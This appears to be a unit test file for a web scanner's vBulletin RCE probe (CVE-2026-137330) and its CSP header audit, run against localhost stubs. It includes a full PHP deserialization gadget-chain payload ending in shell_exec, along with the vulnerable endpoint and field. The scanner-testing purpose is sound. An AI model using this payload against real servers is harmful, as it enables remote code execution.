"""Tests for the 4.7 weekly-improvement checks: vBulletin unauthenticated
RCE proof probe ("vBulletin2Shell", CVE-2026-137330) in wscan/cms.py,
plus the CSP directive audit (ZAP passive rules v80, 2 Dec 2026) in
wscan/checks.py.

No live external scans: every check runs against localhost stub
servers, exactly like the existing tests. Run:
python3 -m unittest discover -s tests -v
"""
import base64
import os
import re
import sys
import threading
import unittest
import urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                ".."))
from wscan import checks as checks_mod  # noqa: E402
from wscan import cms as cms_mod  # noqa: E402
from wscan.client import Client  # noqa: E402
from wscan.core import Findings  # noqa: E402
from wscan.engine import Ctx  # noqa: E402


def _serve(handler):
    srv = ThreadingHTTPServer(("127.0.0.1", 0), handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv, f"http://127.0.0.1:{srv.server_address[1]}"


def _ctx(base):
    F = Findings()
    return Ctx(Client(), F, None, base, {}, lambda m: None), F


# The published vBulletin2Shell payload (vbulletin2shell.com, researcher
# Duarte Santos), URL-decoded, with the command "id". Our builder must
# reproduce it byte-for-byte — any transcription slip in the gadget
# chain (lengths, NUL bytes, class names) breaks the check silently.
_PUBLISHED_POC = (
    'a:2:{i:0;O:32:"vB_Mail_Transport_PhpMailer_Smtp":0:{}'
    'i:1;O:31:"GuzzleHttp\\Cookie\\FileCookieJar":4:{'
    's:36:"\x00GuzzleHttp\\Cookie\\CookieJar\x00cookies";a:0:{}'
    's:39:"\x00GuzzleHttp\\Cookie\\CookieJar\x00strictMode";b:0;'
    's:41:"\x00GuzzleHttp\\Cookie\\FileCookieJar\x00filename";'
    'O:26:"GuzzleHttp\\Psr7\\PumpStream":5:{'
    's:34:"\x00GuzzleHttp\\Psr7\\PumpStream\x00source";a:2:{'
    'i:0;O:23:"GuzzleHttp\\HandlerStack":3:{'
    's:32:"\x00GuzzleHttp\\HandlerStack\x00handler";s:2:"id";'
    's:30:"\x00GuzzleHttp\\HandlerStack\x00stack";a:3:{'
    'i:0;a:1:{i:0;s:8:"constant";}'
    'i:1;a:1:{i:0;s:13:"base64_encode";}'
    'i:2;a:1:{i:0;s:10:"shell_exec";}}'
    's:31:"\x00GuzzleHttp\\HandlerStack\x00cached";N;}'
    'i:1;s:7:"resolve";}'
    's:32:"\x00GuzzleHttp\\Psr7\\PumpStream\x00size";N;'
    's:35:"\x00GuzzleHttp\\Psr7\\PumpStream\x00tellPos";i:0;'
    's:36:"\x00GuzzleHttp\\Psr7\\PumpStream\x00metadata";N;'
    's:34:"\x00GuzzleHttp\\Psr7\\PumpStream\x00buffer";'
    'O:28:"GuzzleHttp\\Psr7\\BufferStream":2:{'
    's:33:"\x00GuzzleHttp\\Psr7\\BufferStream\x00hwm";i:16384;'
    's:36:"\x00GuzzleHttp\\Psr7\\BufferStream\x00buffer";s:0:"";}}'
    's:52:"\x00GuzzleHttp\\Cookie\\FileCookieJar\x00storeSessionCookies";'
    'b:0;}}')


class TestPayloadByteExact(unittest.TestCase):
    def test_published_poc_reproduced(self):
        self.assertEqual(cms_mod._vbulletin_payload("id"), _PUBLISHED_POC)

    def test_canary_command_length_encoded(self):
        # A longer command must re-encode its own serialized length.
        p = cms_mod._vbulletin_payload("echo RXPR0VBABC123")
        self.assertIn('s:18:"echo RXPR0VBABC123";', p)
        self.assertNotIn('"id"', p)


def _b64(text):
    return base64.b64encode(text.encode()).decode()


class TestCanaryProof(unittest.TestCase):
    def test_positive_json_escaped(self):
        # The realistic form: the raw JSON body escapes the quotes.
        token = _b64("RXPR0VBABC123\n")
        body = ('{"errors":[["unexpected_error","Undefined constant '
                '\\"' + token + '\\"]]}')
        self.assertEqual(
            cms_mod._vbulletin_canary_proof(body, "RXPR0VBABC123"),
            _b64("RXPR0VBABC123\n"))

    def test_positive_with_newline(self):
        token = _b64("RXPR0VBABC123\n")
        body = ('{"errors":[["unexpected_error","Undefined constant '
                '"' + token + '"]]}')
        self.assertEqual(
            cms_mod._vbulletin_canary_proof(body, "RXPR0VBABC123"),
            _b64("RXPR0VBABC123\n"))

    def test_positive_without_newline(self):
        body = f'Undefined constant "{_b64("RXPR0VBABC123")}"'
        self.assertEqual(
            cms_mod._vbulletin_canary_proof(body, "RXPR0VBABC123"),
            _b64("RXPR0VBABC123"))

    def test_wrong_canary_no_proof(self):
        token = _b64("SOMEOTHERWORD\n")
        body = ('{"errors":[["unexpected_error","Undefined constant '
                '"' + token + '"]]}')
        self.assertIsNone(
            cms_mod._vbulletin_canary_proof(body, "RXPR0VBABC123"))

    def test_reflected_command_text_is_not_proof(self):
        # A server that merely echoes the request body back contains
        # the command text, but never the base64 of its OUTPUT.
        body = ("<html>echo RXPR0VBABC123<br>"
                "settings=a:2:{...echo RXPR0VBABC123...}</html>")
        self.assertIsNone(
            cms_mod._vbulletin_canary_proof(body, "RXPR0VBABC123"))

    def test_no_error_marker_no_proof(self):
        body = "<html><body>editor rendered ok</body></html>"
        self.assertIsNone(
            cms_mod._vbulletin_canary_proof(body, "RXPR0VBABC123"))

    def test_invalid_base64_no_proof(self):
        body = 'Undefined constant "!!!not-base64!!!"'
        self.assertIsNone(
            cms_mod._vbulletin_canary_proof(body, "RXPR0VBABC123"))


# ================================================ vBulletin fingerprint

_VB_HOME = ("<html><head>"
            "<meta name=\"generator\" content=\"vBulletin 6.2.4\" />"
            "</head><body><h1>My Forum</h1>"
            "<p>Powered by vBulletin</p>"
            "</body></html>")
_VB_EDITOR = ("<html><body><h1>Post editor</h1>"
              "<form><textarea name=\"message\"></textarea></form>"
              "</body></html>")


class TestVbulletinFingerprint(unittest.TestCase):
    def test_generator_high(self):
        cms, conf, _s = cms_mod.detect_cms_from_text(_VB_HOME)
        self.assertEqual((cms, conf), ("vbulletin", "high"))

    def test_powered_by_medium(self):
        body = "<html><body>Powered by vBulletin&reg; Version 5.7.0</body></html>"
        cms, conf, _s = cms_mod.detect_cms_from_text(body)
        self.assertEqual((cms, conf), ("vbulletin", "medium"))

    def test_version_from_generator(self):
        self.assertEqual(cms_mod._version_from_generator(_VB_HOME),
                         "6.2.4")

    def test_other_cms_unaffected(self):
        cms, conf, _s = cms_mod.detect_cms_from_text(
            '<meta name="generator" content="Drupal 11.4.13" />')
        self.assertEqual((cms, conf), ("drupal", "high"))
        cms, conf, _s = cms_mod.detect_cms_from_text(
            '<meta name="generator" content="WordPress 6.8" />')
        self.assertEqual((cms, conf), ("wordpress", "high"))


# ================================================ vBulletin RCE check

def _make_vbulletin_handler(mode, seen):
    """Stub that simulates the vulnerable endpoint's OBSERVABLE
    behaviour: it parses the gadget chain's handler command out of the
    serialized settings and, for an echo command, returns the error
    JSON carrying the base64 of the command's output — exactly what
    unpatched vBulletin returns. It never runs a shell itself.

    mode: "vulnerable" (chain works), "patched" (editor page only),
    "wrong-output" (error JSON, but base64 of a different word),
    "missing" (404 on the endpoint). `seen` records every POST path.
    """
    routes = {"/": _VB_HOME}

    class H(BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"

        def log_message(self, *a):
            pass

        def _send(self, code, body, ctype="text/html"):
            data = body.encode()
            self.send_response(code)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)

        def do_GET(self):
            path = urllib.parse.urlsplit(self.path).path
            if path in routes:
                self._send(200, routes[path])
            else:
                self._send(404, "not found")

        def do_POST(self):
            path = urllib.parse.urlsplit(self.path).path
            seen.append(path)
            length = int(self.headers.get("Content-Length", 0))
            raw = self.rfile.read(length).decode(errors="replace")
            if path != "/ajax/render/contententry_editor":
                self._send(404, "not found")
                return
            if mode == "missing":
                self._send(404, "not found")
                return
            if mode == "patched":
                self._send(200, _VB_EDITOR)
                return
            data = dict(urllib.parse.parse_qsl(raw))
            settings = data.get(
                "conversation[attachments][0][settings]", "")
            m = re.search(
                'HandlerStack\x00handler";s:\\d+:"([^"]+)"', settings)
            cmd = m.group(1) if m else ""
            if mode == "wrong-output":
                token = _b64("SOMEOTHERWORD\n")
            elif cmd.startswith("echo "):
                token = _b64(cmd[5:] + "\n")
            else:
                self._send(200, _VB_EDITOR)
                return
            self._send(200, '{"errors":[["unexpected_error",'
                            '"Undefined constant \\"' + token + '\\"]]}',
                       ctype="application/json")
    return H


class TestVbulletinRceCheck(unittest.TestCase):
    def _check(self, mode, version=None):
        seen = []
        srv, base = _serve(_make_vbulletin_handler(mode, seen))
        try:
            ctx, F = _ctx(base)
            cms_mod.vbulletin_rce_check(ctx, base, "vbulletin", version)
            return list(F.items), seen
        finally:
            srv.shutdown()

    def test_vulnerable(self):
        items, seen = self._check("vulnerable", {"version": "6.2.4"})
        self.assertEqual(len(items), 1)
        f = items[0]
        self.assertEqual(f["severity"], "Critical")
        self.assertIn("CVE-2026-137330", f["title"])
        self.assertEqual(f["cwe"], "CWE-502")
        self.assertEqual(f["confidence"], "Confirmed")
        self.assertIn("contententry_editor", f["url"])
        self.assertIn("RXPR0VB", f["proof"])
        self.assertEqual(seen, ["/ajax/render/contententry_editor"])

    def test_unknown_version_still_probed(self):
        items, _seen = self._check("vulnerable", None)
        self.assertEqual(len(items), 1)

    def test_patched_no_finding(self):
        items, _seen = self._check("patched", {"version": "6.2.4"})
        self.assertEqual(items, [])

    def test_wrong_output_no_finding(self):
        items, _seen = self._check("wrong-output", {"version": "6.2.4"})
        self.assertEqual(items, [])

    def test_missing_endpoint_no_finding(self):
        items, _seen = self._check("missing", {"version": "6.2.4"})
        self.assertEqual(items, [])

    def test_non_vbulletin_never_probed(self):
        seen = []
        srv, base = _serve(_make_vbulletin_handler("vulnerable", seen))
        try:
            ctx, F = _ctx(base)
            cms_mod.vbulletin_rce_check(ctx, base, "wordpress",
                                        {"version": "6.8"})
            self.assertEqual(list(F.items), [])
            self.assertEqual(seen, [])
        finally:
            srv.shutdown()

    def test_full_cms_scan_wires_it(self):
        seen = []
        srv, base = _serve(_make_vbulletin_handler("vulnerable", seen))
        try:
            ctx, F = _ctx(base)
            summary = cms_mod.cms_scan(ctx, base)
            self.assertEqual(summary["cms"], "vbulletin")
            self.assertEqual(summary["version"]["version"], "6.2.4")
            hits = [f for f in F.items
                    if "CVE-2026-137330" in f["title"]]
            self.assertEqual(len(hits), 1)
            self.assertEqual(hits[0]["severity"], "Critical")
        finally:
            srv.shutdown()


# ================================================ CSP directive audit

def _make_csp_handler(csp_value):
    class H(BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"

        def log_message(self, *a):
            pass

        def do_GET(self):
            body = b"<html><body>ok</body></html>"
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", str(len(body)))
            if csp_value is not None:
                self.send_header("Content-Security-Policy", csp_value)
            self.send_header("X-Frame-Options", "DENY")
            self.send_header("X-Content-Type-Options", "nosniff")
            self.send_header("Strict-Transport-Security",
                             "max-age=31536000")
            self.send_header("Referrer-Policy", "no-referrer")
            self.send_header("Permissions-Policy", "camera=()")
            self.end_headers()
            self.wfile.write(body)
    return H


class TestCspDirectives(unittest.TestCase):
    def _check(self, csp_value):
        srv, base = _serve(_make_csp_handler(csp_value))
        try:
            ctx, F = _ctx(base)
            resp = ctx.client.fetch(base)
            checks_mod.headers_check(ctx, [(base, resp)])
            return [f for f in F.items if f["title"].startswith("CSP")]
        finally:
            srv.shutdown()

    def test_parse(self):
        p = checks_mod._parse_csp_directives(
            "default-src 'self'; script-src 'self' 'wasm-unsafe-eval'; "
            "base-uri 'self';")
        self.assertEqual(p["default-src"], ["'self'"])
        self.assertIn("'wasm-unsafe-eval'", p["script-src"])
        self.assertEqual(p["base-uri"], ["'self'"])
        self.assertEqual(
            checks_mod._parse_csp_directives("BASE-URI 'SELF'"),
            {"base-uri": ["'SELF'"]})
        self.assertEqual(checks_mod._parse_csp_directives(""), {})

    def test_no_csp_header_no_csp_findings(self):
        self.assertEqual(self._check(None), [])

    def test_weak_csp_missing_base_uri_and_form_action(self):
        items = self._check("default-src 'self'; script-src 'self'")
        titles = [f["title"] for f in items]
        self.assertIn("CSP Missing base-uri Directive", titles)
        self.assertIn("CSP Missing form-action Directive", titles)
        self.assertEqual(len(items), 2)
        self.assertTrue(all(f["severity"] == "Low" for f in items))
        self.assertTrue(all(f["cwe"] == "CWE-693" for f in items))

    def test_wildcard_base_uri(self):
        items = self._check("default-src 'self'; base-uri *; "
                            "form-action 'self'")
        self.assertEqual([f["title"] for f in items],
                         ["CSP Wildcard base-uri Directive"])
        self.assertEqual(items[0]["severity"], "Low")

    def test_wasm_unsafe_eval_informational(self):
        items = self._check("default-src 'self'; base-uri 'self'; "
                            "form-action 'self'; script-src 'self' "
                            "'wasm-unsafe-eval'")
        self.assertEqual([f["title"] for f in items],
                         ["CSP Allows wasm-unsafe-eval"])
        self.assertEqual(items[0]["severity"], "Info")

    def test_strong_csp_no_findings(self):
        items = self._check("default-src 'self'; base-uri 'self'; "
                            "form-action 'self'; script-src 'self'")
        self.assertEqual(items, [])


if __name__ == "__main__":
    unittest.main()
